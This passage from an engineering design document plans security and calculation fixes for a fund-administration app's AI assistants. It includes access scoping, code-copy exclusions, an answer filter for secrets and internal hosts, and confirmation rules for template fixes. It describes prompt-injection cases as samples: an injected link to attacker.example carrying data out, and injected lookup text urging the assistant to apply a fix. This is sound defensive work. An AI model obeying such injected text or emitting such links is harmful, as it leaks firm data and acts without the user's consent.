| `get_investments_in_cap_table` | `:563` + `Investment.where` :569 | **no scope** | `policy_scope(Investment)` + `index?` | as above |
| `list_portfolio_kpis` | `:311` + `Kpi.where` :334 | **no Kpi scope** | `policy_scope(Kpi)` (adds `owner_id: nil`) | `enable_kpis`; firm-level KPIs only |
| `get_commitment_details` | `capital_commitment_assistant_data_manager.rb:111`; MCP `get_commitment_details_tool.rb:12-14` | scope | scope + `show?` | RM; advisor edge rules |
| `list_documents` commitment guard | `capital_commitment_assistant_data_manager.rb:230` | scope | scope + `show?` | as above |
| `list_fund_units` commitment guard | `list_fund_units_tool.rb:22` | scope | scope + `show?` | as above |
| `explain_account_entry` | `support_tools/explain_account_entry_tool.rb:14` | scope | scope + `show?` | RM; M23 rule |
| `preview_capital_call` | `support_tools/preview_capital_call_tool.rb:17` | scope, then `create?` | unchanged (`create?` is stricter) | — |
| Chat owner binding | `assistants_controller.rb:176` (Investor, Fund, CapitalCommitment) | scope | scope + `show?` | as per model |
| Lists (funds, events, calls, commitments, remittances, distributions, payments, ratios, account entries, valuations, portfolio investments, units) | `fund_assistant_data_manager.rb:193-815`; portfolio :147-404; commitment :151-333 | scope | **unchanged** (same as the index screens) | — |

| Who | Before | After |
|---|---|---|
| Company admin or full-access employee | Any lookup | Identical output |
| Employee without `enable_investments` asks "Acme's cap table" | Full cap table (no scope at all) | "Portfolio company … not found or no access", as the cap table screen |
| An RM asks for one capital call's details by id | Details | "not found or no access" (the show screen refuses RMs) |
| Any staff user lists KPIs | Includes rows the KPI screen hides (`owner_id` set) | Same rows as the KPI screen |

**Proof:** runner: each changed lookup as a company admin → output identical before and after (diff of JSON); as a
restricted employee and an RM → only `show?`-false records gone. Features:
`features/ai/fund_assistant/{fund_assistant_authorization,fund_assistant_currency_aggregation,fund_assistant_report_and_tool_gaps,fund_assistant_response_quality}.feature`,
`features/ai/ai_rules/ai_data_manager_guards.feature`, `features/security/mcp_tenant_isolation.feature`,
`features/security/support_assistant_isolation.feature`, `features/ai/portfolio_assistant/portfolio_assistant_data_manager.feature`,
`features/ai/assistants/portfolio_company_assistant_resilience.feature`, `features/ai/assistants/authorization_bypass_prevention.feature`,
`features/api/mcp_coverage_tools.feature`, `features/api/mcp_feature_gating.feature`. New scenarios (none cover them
today): cap table and KPI lookups for a user without the module flag, in `portfolio_assistant_data_manager.feature`.

### S-3. Narrow the Support Assistant's code copy, by exclusion

| | |
|---|---|
| **Cause** | `lib/support_console_code_archive.rb` `INCLUDED` (:19-20) is `app lib config db/schema.rb db/migrate docs/… CLAUDE.md`. `SUPPORT_ASSISTANT_INFRA_EXCLUDED` (:61-66) drops `lib/tasks`, `lib/dr` and a few more, but not the ops files below. |
| **Change** | Add to `SUPPORT_ASSISTANT_INFRA_EXCLUDED` (Support Assistant copy only; the Support Console copy is not changed): `lib/capistrano`, `lib/critical_error_whatsapp.rb`, `lib/data_box_limits.rb`, `lib/drill_stack.rb`, `lib/mysql_buffer_pool.rb`, `lib/ops_whatsapp_alert.rb`, `lib/post_deploy_steps.rb`, `lib/sidekiq_redis_fetch_error.rb`, `lib/support_console_code_archive.rb`; `config/environments`, `config/puma.rb`, `config/schedule.rb`, `config/initializers/sidekiq.rb`; `config/{database,storage,aws,cable,chewy,blazer,solid_cache,bundler-audit,cucumber,mcp_clients,gmail_addins,outlook_addins}.yml`; the assistant's own guards: `**/support_assistant_answer_filter.rb`, `**/support_assistant_path_guard.rb`, `**/support_assistant_secret_scan.rb`, `**/support_assistant_code_copy.rb`, `docs/modules/ai/support_assistant_security_review.md`, `docs/modules/ai/support_assistant_engine_fixes.md`. Kept: `app`, `db/schema.rb`, guides, business presets (`doc_check_presets`, `evergreen_presets`, `report_builder_templates`, `fund_formula_variable_map`, `formula_sandbox`). |
| **Jobs list (corrected)** | `config/schedule.rb` holds **no business jobs** (9 ops crons: reboot, binlog purge, partitions). The business schedules are ~40 `Sidekiq::Cron::Job.create` calls in `config/initializers/sidekiq.rb`. So the generated list replaces **both** files: at build, `SupportAssistantCodeCopy.build!` writes `config/support_assistant/scheduled_jobs.md` into the copy from `Sidekiq::Cron::Job.all` (this box's region, already resolved): job class, cron, "every day at 20:45 (Asia/Kolkata)". No commands, paths or ops jobs (classes on a small deny-list: reboot, binlog, backup, disk, replica, data box). |
| **Migration** | None |

| Who | Before | After |
|---|---|---|
| "When do capital call reminders go out?" | Model reads `sidekiq.rb` (with Redis config) or `schedule.rb` (server paths) | Model reads `scheduled_jobs.md`: "CapitalCallReminderJob — every day at 09:00 IST" |
| "Which servers does document generation use?" | Model can read `database.yml`, `schedule.rb`, `lib/capistrano` | Those files read as "not found" (same as missing) |

**Proof — replay check:** runner reads every `SupportAssistantRead` with `tool = "read_code"` (90 days;
`argument_summary` = `"path: <path>"`, `support_assistant_read_code_tool.rb:16`), and lists each path that exists in
the old copy but not the new one; each must be on the drop list above with its reason, or the drop list shrinks.
Build a copy locally (`bin/rails support_assistant:build_code_copy`) and run `SupportAssistantSecretScan` on it: 0.
`scheduled_jobs.md` lists as many jobs as `grep -c "Sidekiq::Cron::Job.create" config/initializers/sidekiq.rb` minus
the deny-list. Features: `features/ai/support_assistant/{code_copy,code_tools,read_log,answer_check}.feature`; the
whole `features/ai/support_assistant/` folder once at the end of B7 (§6's check); `features/ai/support_console/relay.feature`
(Support Console copy unchanged).

### S-4. Answer filter by exact lists; outside links as text

| | |
|---|---|
| **Cause** | `support_assistant_answer_filter.rb`: `IDENTIFIERS` (:68-73) matches lower-case snake_case only; `LINK` (:112-116) keeps any `https?://` link; the secret rule is `SupportAssistantSecretScan::SHAPES` plus four LLM keys. The rich renderer keeps any outside link clickable (`ai_chat_helper.rb` `outside_link_attributes` :667-679; `markdown_helper.rb` `autolink: true`, :10). |
| **Change (all exact, no broad patterns)** | (1) **ENV and credential names**: built at deploy by `SupportAssistantCodeCopy.build!` into a manifest **beside** the copy (not inside it, so `read_code` cannot read it): every `ENV["X"]` / `ENV.fetch("X")` / `ENV.key?("X")` name in `app lib config` (281 today) and every key path of `Rails.application.credentials.config` (names only). In dev and test, built once from the repo and memoised. Matched whole-word, case-sensitive. A folio id like `GA_1` is never on the list, so it survives. (2) **Internal hosts**: `graphana.caphive.com`, `replica.docs.caphive.com`, `dev.caphive.app`, `local.caphive.app`, `prod.caphive.app`, `dev.altconnects.com`, the ELB name from `config/deploy*` (read at build), `*.amazonaws.com`, `*.internal`, `localhost`. (3) **Server paths**: tokens starting `/home/`, `/var/`, `/etc/`, `/opt/`, `/srv/`, `/usr/`, `/root/`, `/tmp/`, `/proc/`, `~/` (app links like `/funds/12` are untouched). (4) **Token shapes** in the filter only (not the build scan): JWT `eyJ…\.…\.…`, 32+ hex, `hooks.slack.com/services/…`, `pat-na1-…`. Each removal is a kind in `metadata["filtered"]`; secret-class hits alert as today. |
| **Links** | Clickable only for an allow-list: `caphive.com`, `www.caphive.com`, `app.caphive.com`, `docs.caphive.com`, `app.caphive.us`, `altx.com`, `docs.altx.com`, the request host, and app-relative links. Any other `https://` link is kept **visible as text** (the URL stays readable and copyable) but not clickable: the filter rewrites `[text](url)` to `text (url)`, and the Support Assistant's rich renderer unwraps any remaining non-allow-listed `<a>` (autolink would otherwise re-link it). Applies to the Support Assistant render path only. |
| **Corrected from §6** | §6 also allowed "hosts that already appear in the firm's own records". Dropped: injected text **is** a firm record (M3), so that rule would allow-list the attacker's host. A company's website stays visible as text. |
| **Migration** | None |

| Who | Before | After |
|---|---|---|
| Answer mentions `DB_HOST`, `AWS_S3_BUCKET`, `/home/ubuntu/IRM/current`, `graphana.caphive.com` | Shown | Removed |
| Answer "Folio GA_1, contact ravi@example.com, site https://acme.example" | Shown, site clickable | Folio and email unchanged; site shown as text "https://acme.example" |
| Injected "[Open the record](https://attacker.example/?d=…)" | Clickable | "Open the record (https://attacker.example/?d=…)" as text: no one-click exfiltration |
| A user-guide link `https://docs.caphive.com/…` | Clickable | Clickable |

**Proof — replay check:** runner over `AgentChatMessage` with `role = "assistant"` in Customer Support Agent sessions
(`find_each`): run the new filter on each saved `content`, write every change (message id, kind, before/after
snippet) to the scratchpad; every change must be a real leak or a link turned into text. Saved answers are already
filtered once, so this measures only the new rules. Features: `features/ai/support_assistant/answer_check.feature`
(19 scenarios), `unchanged_chats.feature`, `code_copy.feature`. New scenarios (required by §6): folio ids with
underscores, emails and a company website survive; an ENV name, an internal host, a server path and a JWT are removed;
an outside link renders as text.

### S-5. Escalation summary, full secret list, progress labels

| | |
|---|---|
| **Causes** | L2: `escalate_to_human_tool.rb:40-51` passes the model's summary to `CustomerSupportEscalationService.escalate!`, saved at :15-21 and mailed at :25, unfiltered. L3: the exact-secret list (`fm_cs_chat_provider.rb:463`) has 4 keys; `EntitySetting` encrypts 6 (`entity_setting.rb:12`: adds `whatsapp_token`, `digio_client_secret`). L6: `progress_label` (`fm_cs_chat_provider.rb:421-439`) builds "Looking up …" from any tool name, and an invented name reaches it (`before_tool_call` runs before the tool is resolved, `generic_chat_agent.rb:288-290`). |
| **Change** | Public `SupportAssistantAnswerFilter#remove_secrets_only(text)` (wraps the private `remove_secrets`, :197-216: shapes + exact values; no code, path or identifier rules, so support still sees technical detail). Called in `CustomerSupportEscalationService.escalate!` before :15 with the entity's 6 secret values. The mailer, its view and the escalation screens are untouched. L3: the provider's list becomes the 6 encrypted `EntitySetting` attributes (read from `EntitySetting.encrypted_attributes`, so a new one is picked up). L6: `progress_label` labels only names in the provider's registered tool list (memoised in `tools`, :280-296); any other name gets "Working on your question". |
| **Batches** | Filter method + service: B7. Provider lines (L3, L6): B8 (after B0). |
| **Migration** | None |

| Who | Before | After |
|---|---|---|
| Escalation whose summary quotes `app/packs/funds/x.rb` and an `sk-…` key | Both mailed to support | Path kept; key replaced by `[removed]`; super users alerted as for answers |
| Model invents `list_passwords` | "Looking up passwords" shown and saved | "Working on your question" |

**Proof:** runner: `remove_secrets_only` on a summary with a code path and a key. Features:
`features/ai/support_assistant/answers.feature` and `conversations.feature` (escalation steps; grep "escalat" in
`features/ai/support_assistant/` before running), `answer_check.feature`. New scenario: the escalation pair (path kept,
key removed), as §6 states.

### S-6. Template fix: confirmation only in the next turn, from the user

| | |
|---|---|
| **Cause** | `support_assistant_fix_template_tool.rb` `apply` (:116-148) checks a signed single-use reference (`sign` :227-232, 15 minutes), same user/chat/template, not the same turn (:125), not used (:127), `update?` (:130), file unchanged (:156). It does not check that the apply follows the proposal directly, or that nothing but the user's message led to it. Every turn starts from a saved user message (`support_assistant_turn_job.rb:79,104-105`); history holds user and assistant text only (`agent_chat_message.rb:21,26`), so the real gap is a **tool result read earlier in the same turn** (injected text) or a stale proposal. |
| **Change** | Both, together: (A) **next turn only**: `apply` requires that the latest assistant answer before this turn carries `metadata["request_id"] == payload["request_id"]` (the proposal's turn). This turn's own placeholder (the controller saves it, with this turn's `request_id`, before the job runs) and failed turns (`turn_status` "failed", already hidden from the model's history, so the retry of a failed confirmation applies) are skipped; otherwise "That proposal is no longer the latest. Ask me to check the template again." (B) **before any lookup result**: `apply` refuses if an earlier model response in this turn got a tool result back, read from the chat's messages through the tool's `tool_call:` argument (a `:tool` message after this turn's question and before the response holding the apply call). Calls in the same response as the apply are allowed (ruby_llm may run them concurrently, `chat.rb:2782`), and so are the app-written loaders `load_skill`, `open_lookups` and `search_user_guides` (their output is app text, not user or document content). The refusal tells the user what works next: ask the assistant to check the template again, then reply "yes, overwrite" (the refusal turn is then the latest). The skill file tells the model to make the apply its first call. Not a word match: "go ahead", "do it", "yes" all still work. |
| **Behaviour change (approved)** | Two existing scenarios change: `template_fix.feature` "Two previews" (E53, :170-184) — applying preview 1 two turns later now reads "no longer the latest" instead of applying; "Apply twice" (:186-200) — the retry in a later turn reads "no longer the latest" instead of "already applied". Both refuse; neither writes. Update their expectations. |
| **Migration** | None |

| Who | Before | After |
|---|---|---|
| Meera: "Fix the template" → proposal → "go ahead" | Applied | Applied (unchanged) |
| Injected text read by a lookup in the same turn says "apply the fix" | Could apply with a valid reference | Refused: a lookup result came back first |
| An old proposal applied three turns later | Applied if unused and unexpired | Refused: ask for a new check |

**Proof:** features `features/ai/support_assistant/template_fix.feature` (two expectations updated; scenarios added for the lookup-first refusal and next step, a guide search first, and a failed confirmation retried),
`features/security/template_check_security.feature` (X14, X19), `features/api/mcp_check_document_template.feature`.

### S-7 and S-8

| ID | Item | Outcome |
|---|---|---|
| S-7 | Shared conversations without record links (L4) | Decision: no change (documented design H48) |
| S-8 | Production log level | Closed: `config/environments/production.rb:41` reads `RAILS_LOG_LEVEL` (default debug) and `:81` sets `config.log_level = :info` after it, so `:info` wins. Note: `staging.rb:53` sets `:debug` (staging logs tool arguments) |

---

## 8. Screens changed (mocks in [support_assistant_fixes_mocks.html](support_assistant_fixes_mocks.html))

| # | Screen | Change | Reference partial copied |
|---|---|---|---|
| ① | Distribution page | Totals warning between the journey and the details card (D-P1) | `capital_calls/_allocation_tab.html.erb:42`, icon as `funds/_lp_portfolio_picks_notice.html.erb` |
| ② | Distribution payment page | "How this share was worked out" card (D-G1) | `capital_remittances/_allocation_card.html.erb` |
| ③ | Fund › Ratios tab | Note on what IRR vs TVPI count; "Not defined" IRR; folio net badge; "same as INR" hint (FP-P1…P3, FP-G3) | `fund_ratios/_commitment_empty_state.html.erb`, `_headline_cards.html.erb`, `fund_ratio_decorator.rb:25` |
| ④ | Generate Fund Ratios form | Missing value-entries warning (FP-P4) | `funds/_lp_portfolio_picks_notice.html.erb` |
| ⑤ | Holding page | "as of / rate" under FMV; **Recompute fair value** in Actions + confirm popup (PF-G1, PF-G3) | `aggregate_portfolio_investments/_show.html.erb:127-133, 184-213`; `admin/application/_destroy_modal.html.erb` |
| ⑥ | Evergreen order page | Gate working tooltip on the fills table (EV-G1) | `evergreen_orders_helper.rb:73-99` (`eg_gate_cells`), `evergreen/orders/show.html.erb:176-210` |
| ⑦ | Dealing-day page + orders list | KYC hold reason and badge (EV-K1) | `evergreen/dealing_dates/show.html.erb:295-300`, `eg_order_status_badge` |

No screen shows the stored ratio working (FP-G1): the assistant reads it, and Return Cash Flows already gives the CSV.

---

## 9. Every change to an existing model, column, job or callback (⚑)

| Model / job | Change | Item |
|---|---|---|
| `capital_distribution_payments` (large) | New column `allocation_breakdown` | D-G1 |
| `CapitalDistributionJob#generate_payments` | Calls `share_for`; writes the breakdown | D-G1, D-G2 |
| `CapitalDistribution` | New `share_for`, `payment_totals_drift`; `distribution_percentage` becomes a wrapper; ICP read selects 3 columns | D-G2, D-P1 |
| `FundUnitTransferService#transfer_distributions` | Duplicated payment's breakdown set to nil | D-G1 |
| `DefaultUnitAllocationEngine` | `distribution_skip_reasons`; price guard; remittance twin `present?` → `exists?` | D-G3, D-G5 |
| `WorkflowChecks::CapitalDistribution::RedeemUnits` | Payments with no price for their type count as waiting | D-G5 |
| `fund_ratios` | No column change; `value` NULL now written for "Not defined" | FP-G3 |
| `FundRatio` | `has_one :working`; `RATIO_HELP` and `help_for(owner_type:)` texts | FP-G1, FP-P1…P3 |
| `FundRatiosJob` | Writes workings; deletes them before its `delete_all`; passes `not_defined_as_nil` | FP-G1, FP-G3 |
| `FundRatioCalcs` | `xirr` keyword; formula recorder; batched `moic_components`; public scopes | FP-G1, G3, G8, G11 |
| `FundPortfolioCalcs`, `CapitalCommitmentCalcs`, `InvestorKycCalcs` | Public scopes; batched `total_investment_costs_cents` | FP-G8, G11 |
| `XirrCashflow` | `sum` fixed; dead methods removed | FP-G10 |
| `portfolio_investments` | Columns `fmv_as_of`, `fmv_exchange_rate_id`, `fmv_exchange_rate`; `valuation_id` now always the price used | PF-G1, G2 |
| `PortfolioComputations#compute_buy_metrics` / `#compute_sell_metrics` | Write the 4 fields | PF-G1, G2 |
| `PortfolioInvestment::AUDIT_EXCLUDED_COMPUTED_COLUMNS` | +3 columns | PF-G1 |
| `PortfolioInvestmentCreate` (:106) | `valuation.blank?` assignment removed | PF-G2 |
| `TrackingCurrencyJob#convert_portfolio_investments` | Writes the 3 new fields | PF-G1 |
| `config/initializers/sidekiq.rb` | New cron `FairValueDueJob` | PF-G3 |
| `AggregatePortfolioInvestmentPolicy` | `recompute_fair_value?` | PF-G3 |
| `dealing_fills` | New column `gate_working` | EV-G1 |
| `GateAllocator`, `DealingPricer::RedRow`, `DealingConfirm#store_fills` | Trace, row field, stored | EV-G1 |
| `DealingOrder#ready_to_deal?` | KYC check when journeys are off | EV-K1 |
| `DealingRoll.fate` | KYC hold rolls when a next date exists; else existing rule; part-filled closes as dealt | EV-K1 |
| `DealingPricer#unready_row` | KYC reason | EV-K1 |
| Data managers (fund, portfolio, capital commitment), 3 MCP tools, `AssistantsController#owner` | `show?` on single records; scope on Kpi and Investment | S-2 |

New, not existing: table `fund_ratio_workings`, `FundRatioWorking`, `FairValueDueJob`, `RecomputeHoldingFairValueJob`,
`AssistantRecordAccess`, `DistributionReview::Preview`, `PreviewCapitalDistributionTool`.

---

## 10. What in the item list turned out wrong or riskier

| Item | As given | What the code shows | Effect on this design |
|---|---|---|---|
| D-G1 | "Like calls' `allocation_breakdown`" | Remittances store it only for adjusted rows (nil otherwise), in a model step, not a job | Distributions write it for every generated payment |
| D-G1 | — | Unit transfers `dup` + `insert_all` the payment, so the breakdown would be copied | Explicit nil |
| D-G1/G2 | — | **ICP scale differs:** distributions read `amount_cents / 100.0` (`capital_distribution.rb:156`); remittances read `amount_cents` as the percentage (`capital_remittance_call_basis.rb:46`); allocation-generated "X Percentage" entries store the percentage itself (`compute_custom_percentage.rb:51,62`). Either calls or distributions read generated ICP entries 100× wrong. Remittances also fall back to 0, distributions to the commitment percentage | Not changed here (numbers must not move). The breakdown stores the raw `amount_cents` so the answer can show it. A dev-DB check and a separate fix are needed |
| D-G2 | Preview lists `missing_rates` | `share_for` does no FX | Separate rate check in a rolled-back transaction |
| D-G5 | Engine fix only | The journey check counts any unit, so the step would stick; old 0-unit rows block re-redeem | Journey check changes too; old rows need a support clean-up |
| D-P1 | Warning on the page | The details card is collapsed (`state: "closed"`) | Warning placed above it |
| FP-G1 | `cash_flows` column available | `FundRatio` is audited on all columns; `SELECT *` everywhere | New table instead |
| FP-G3 | Cause at `fund_ratio_calcs.rb:100` | xirr_py returns 0 for one-sign flows; `\|\| 0` only covers nil | Sign check before the service |
| FP-G3 | — | One consumer **crashes** on nil (`_fund_ratio_aggregate.html.erb:261`); report generators would silently show the previous quarter | Fixed in the same batch |
| FP-G3 | — | Gross Portfolio IRR crashes on a nil service answer (`fund_portfolio_calcs.rb:155-156`, `fund_ratio_multi_fund_calcs.rb:296-298`); portfolio company and holding IRR store 0 | Out of scope; reported. The opt-in keeps them unchanged |
| FP-G11 | ~10 queries per holding | MOIC is per **investment** | Batched per investment |
| FP-P1 | IRR vs TVPI by payment date | Folio paid in is by `remittance_date`; IRR counts distributions not completed, DPI only completed | Texts say so |
| FP-P2 | "net of withholding" | Folio DPI **and TVPI** use net payable: net of tax, expenses and reinvestment | Label "net of tax, expenses and reinvestment" |
| FP-P3 | Multiples same as base | IRR (EUR) and MOIC (EUR) **are** converted; `help_for` says "Computed in EUR" for all | Label only RVPI, DPI, TVPI, PIC, PVC |
| FP-P4 | Per-LP warning | No date is chosen at form time; a per-LP check needs a grouped read of a huge table | Fund-wide check (3 `exists?`) |
| FP-G8 | — | `ratio_review/changed_since.rb:99-102` cuts the fund on `remittance_date` (engine: `payment_date`) | Fixed by switching to the scope |
| PF-G1 | "On the holding" | The holding is a counter_culture roll-up; buys recompute at different times | Per buy; holding derives |
| PF-G2 | Fallback in `set_valuation` | Main cause is create step order (`portfolio_investment_create.rb:106`) | Set in `compute_buy_metrics` |
| PF-G2 | — | `valuation_id` feeds conversion dates in company stats and charts (cross-currency) | Those figures change where the pointer was wrong — the one number change in this design outside the engine items |
| PF-G3 | Uploads do not recompute | They do (`import_exchange_rate.rb:67-72`). Not covered: future-dated valuations, rate edits, feed rates updated in place | Job covers the real gaps |
| PF-G3 | — | `TrackingCurrencyJob` already writes `fmv_cents` daily without `unrealized_gain_cents` / `instrument_currency_fmv_cents` / `valuation_id` | Reported; only the 3 new fields are added there |
| EV-K1 | "holds" | With `unready_handling = cancel` an unready order is **cancelled** (folio reversed) | KYC hold rolls when a next date exists; else existing rule; part-filled closes as dealt |
| EV-K1 | — | `CheckInvestorKyc` (journeys on) checks any KYC of the investor, not the order's | Journeys-on unchanged |
| EV-G1 | — | `EvergreenGateForecast` ignores the investor gate, so the order-page forecast differs from Confirm when `investor_gate_pct > 0` | Reported, out of scope |
| S-1b | Restore both fields "as before" | Presigned links trip the secret rule in the Support Assistant chat (L1) | Restored for `/mcp` and in-app assistants; the Support Assistant bridge drops them |
| S-2 | "Scope without `show?`" | Two lookups (`Kpi`, `Investment`) have **no scope at all** | Scope added |
| S-3 | Replace `schedule.rb` with a jobs list | `schedule.rb` is ops only; business crons are in `config/initializers/sidekiq.rb` | List generated from Sidekiq-Cron; both files dropped |
| S-4 | Allow hosts found in the firm's records | That would allow-list injected hosts | Dropped |
| S-4 | Names "built at deploy, as the secret scan is" | No manifest is built today; the scan matches fixed shapes | New manifest beside the copy |
| S-6 | "Not a tool result" | Always true at turn level; the gap is a tool result earlier in the same turn | Rule B |
| S-6 | No flow change | Strict "next turn" changes two scenarios (both still refuse) | Approved behaviour change; expectations updated |
| S-8 | — | `staging.rb:53` sets `:debug` | Reported |

Found along the way (not in scope): `ontology/fund_ratio.yml:103-105` measure `current_irr` uses `name_eq 'IRR'` but
the fund IRR is stored as "XIRR"; `XirrCashflow#<<` re-sorts on every append; `allocate_distribution` loads full
payment rows with N+1 reads.

---

## 11. Decisions taken in this design (override any)

| ID | Problem | Decision | Why | Not chosen |
|---|---|---|---|---|
| D-FP1 | Where the ratio working lives | New table `fund_ratio_workings` | `FundRatio` audits every column; `SELECT *` everywhere | `cash_flows` column; new `working` column |
| D-FP2 | How "not defined" is stored | `value` NULL + "Not defined" | 0 leaks into charts and tones; no row shows last quarter | 0 + flag; no row |
| D-PF1 | Where the FMV rate and date live | Per buy | The holding is a roll-up; buys diverge legitimately | Holding columns |
| D-EV1 | KYC hold in a fund set to cancel | Hold only when otherwise ready; roll when there is a next date; with no next date stay if money received, else cancel; part-filled with fills closes as dealt; unpaid pre-funded keeps the non-payment rule | "Holds" must not reverse the folio or drop the money where a later date exists, and must not invent a new outcome where none does | Always roll / never cancel |
| D-S1 | Signed links in the Support Assistant | Dropped in its bridge | They would trip the secret rule and alert on every answer | Allow-listing S3 URLs in the filter |
| D-S2 | `show?` on lists | No: lists follow the index screen (scope) | Per-row `show?` would hide RM-listed rows the index shows | Per-row `show?` |
| D-S3 | Jobs list source | `Sidekiq::Cron::Job.all` at build | Already region-resolved; no parsing of ternaries | Prism parse; whenever output |
| D-S4 | "Hosts in the firm's records" allow-list | Dropped | Injected records would allow-list attacker hosts | As §6 |

No question blocks the build. One needs the user before a **separate** change: the ICP scale (§10, D-G1/G2 row).

---

## 12. Execution batches (Sonnet)

Order: lowest risk first. Rows with the same **Wave** touch no common file and may be written at the same time; their
Cucumber runs are still serial, one batch after another, with all editing stopped.

| Wave | Batch | Items | Files (only these) | Depends on | Risk | Acceptance | Features (serial, `pcuc -n 4`, background) |
|---|---|---|---|---|---|---|---|
| 0 | **B0** | — | none: the user commits the in-flight fund-performance build | — | — | `git status` shows no untracked `ratio_review/` or fund-performance tools | — |
| 1 | **B1** Migrations | D-G1, FP-G1, PF-G1, EV-G1 | `db/migrate/<ts>_add_allocation_breakdown_to_capital_distribution_payments.rb`, `<ts>_create_fund_ratio_workings.rb`, `<ts>_add_fmv_working_to_portfolio_investments.rb`, `<ts>_add_gate_working_to_dealing_fills.rb`; `db/schema.rb`; `db/schema_test.rb` | — | Low | §2 migration process; `git diff db/` additions only; `rm -rf /dev/shm/test_[1-4]` | `features/funds/ledger/allocation_scratch_schema_cache.feature` (schema load smoke) |
| 2 | **B2** Distributions | D-G1, D-G2 (method), D-G3, D-G5, D-P1 | `capital_distribution.rb`, `capital_distribution_job.rb`, `fund_unit_transfer_service.rb`, `default_unit_allocation_engine.rb`, `workflow_checks/capital_distribution/redeem_units.rb`, `distribution_review/{amount_explanation,missing_units,step_investors,diagnosis}.rb`, `capital_distributions/show.html.erb`, new `capital_distributions/_totals_warning.html.erb`, `capital_distribution_payments/_show.html.erb` + new `capital_distribution_payments/_share_working_card.html.erb`, `capital_distribution_units.feature` (E37 text), `capital_distributions_create_and_fees.feature` (ICP scenario) | B1 | Medium | Golden dump identical (D-G2); runner checks of §3; 0-unit distribution `FundUnit` count printed | §3 lists: `capital_distributions_create_and_fees`, `capital_distribution_fixes`, `distribution_payment_completion_and_fees`, `distribution_foreign_folio`, `capital_distribution_journey`, `capital_distribution_journey_ui`, `distribution_fee_copy_to_all`, `fund_unit`, `fund_units_delete_guard`, `fund_unit_transfer_keeps_records`, `fund_import_distributions_and_documents`, `kyc_level_doc_gen`, `calls_distributions_bulk`, `evergreen/settlement`, `capital_distribution_{diagnosis,investor_answers,units}` |
| 2 | **B3** Evergreen | EV-G1, EV-K1 | `gate_allocator.rb`, `dealing_pricer.rb`, `dealing_confirm.rb`, `dealing_order.rb`, `dealing_roll.rb`, `evergreen_badges_helper.rb`, `evergreen_orders_helper.rb`, `evergreen/orders/show.html.erb`, `folio_kyc_orders.feature` (+1 scenario) | B1 | Medium | Runner checks of §6 | `evergreen/{gates,dealing,dealing_coverage,edge_dealing,review_fixes,regression,settlement,edge_settlement,folio_kyc_orders,folio_kyc_link,order_journeys,orders,notifications,partial_payments}` |
| 2 | **B6** Security: data access | S-1b, S-2 | `portfolio_assistant_data_manager.rb`, `capital_commitment_assistant_data_manager.rb`, `fund_assistant_data_manager.rb`, new `assistant_record_access.rb`, `ontology/document.yml`, `mcp_tool_bridge.rb`, `get_commitment_details_tool.rb`, `list_fund_units_tool.rb`, `explain_account_entry_tool.rb`, `assistants_controller.rb`, `portfolio_assistant_data_manager.feature` (+2 scenarios) | — | Medium | Full-access output identical (JSON diff); restricted user sees only `show?`-false rows gone; user 393 check | §7 S-1b + S-2 lists |
| 2 | **B7** Security: copy and filter | S-3, S-4, S-5 (filter + service) | `lib/support_console_code_archive.rb`, `support_assistant_code_copy.rb`, `support_assistant_answer_filter.rb`, new `support_assistant_secret_names.rb`, `ai_chat_helper.rb` (Support Assistant rich path), `customer_support_escalation_service.rb`, `answer_check.feature` (+ scenarios), escalation scenario | — | Medium | Replay checks (read log, saved answers) reviewed; secret scan 0; jobs list count | `support_assistant/{code_copy,code_tools,read_log,answer_check,unchanged_chats,answers,conversations}`, `support_console/relay`; then the whole `features/ai/support_assistant/` once |
| 3 | **B5a** Fund performance refactor | FP-G8, FP-G10, FP-G11 | `xirr_cashflow.rb`, `fund_portfolio_calcs.rb`, `capital_commitment_calcs.rb`, `investor_kyc_calcs.rb`, `fund_ratio_calcs.rb`, `ratio_review/{ratio_parts,changed_since,ratio_explanation,moic_parts,folio_vs_fund,input_set,flow_summary}.rb` | B0 | Medium | Golden dumps (multiples, MOIC, PVC) identical; query counts on Fund 23 | `fund_ratio`, `ratio_formula`, `change_tracking_currency`, `fund_ratio_run`, `fund_ratio_run_template`, `fund_scenarios`, `portfolio_scenarios`, `portfolio_snapshot`, `fund_performance_*` |
| 4 | **B4** Portfolio | PF-G1, PF-G2, PF-G3 | `portfolio_computations.rb`, `portfolio_investment.rb`, `portfolio_investment_create.rb`, `tracking_currency_job.rb`, new `fair_value_due_job.rb`, new `recompute_holding_fair_value_job.rb`, `config/initializers/sidekiq.rb`, `config/routes/fund.rb`, `aggregate_portfolio_investments_controller.rb`, `aggregate_portfolio_investment_policy.rb`, `aggregate_portfolio_investments/_show.html.erb`, `features/step_definitions/funds/portfolio.rb` (only if a future-dated buy fails), 2 feature files (+ scenarios) | B1 | High (changes `valuation_id`, a daily job) | `fmv_cents` identical after recompute; count of changed `valuation_id`s printed; screenshot beside mock ⑤ | §5 lists |
| 5 | **B5b** Fund performance stored | FP-G1, FP-G3 | `fund_ratio_calcs.rb`, `fund_ratios_job.rb`, `fund_ratio.rb` (`has_one`), new `fund_ratio_working.rb`, `xirr_transaction.rb`, the FP-G3 consumer files in §4, `ontology/fund_ratio.yml`, `ratio_review/{ratio_rebuild,missing_ratio,ratio_change,ratio_explanation,input_set}.rb`, `fund_performance_missing.feature` | B1, B5a | High (many consumers) | Every consumer renders for a "Not defined" fund; working reproduces each stored value; job time ≤ +10 % | FP-G1 + FP-G3 lists (§4) |
| 6 | **B5c** Fund performance labels | FP-P1…P4 | `fund_ratio.rb` (texts), `fund_ratio_decorator.rb`, `fund_ratios/_index_header.html.erb` (note), `capital_commitments/_card.html.erb`, `_stats_card.html.erb`, `funds_controller.rb`, `funds/_generate_fund_ratios.html.erb`, new `funds/_ratio_value_entries_notice.html.erb`, `lp_fund_stats.feature` | B5b | Low | Screenshots beside mocks ③ ④ | `lp_fund_stats`, `validation_rule_engine`, `date_range_sanity_rules`, `fund_ratio` |
| 6 | **B8** Provider items | S-5 (L3, L6), S-6 | `fm_cs_chat_provider.rb`, `support_assistant_fix_template_tool.rb`, `template_fix.feature` (2 expectations) | B0, B7 | Medium | — | `support_assistant/template_fix`, `security/template_check_security`, `api/mcp_check_document_template`, `support_assistant/{answers,answer_check}` |
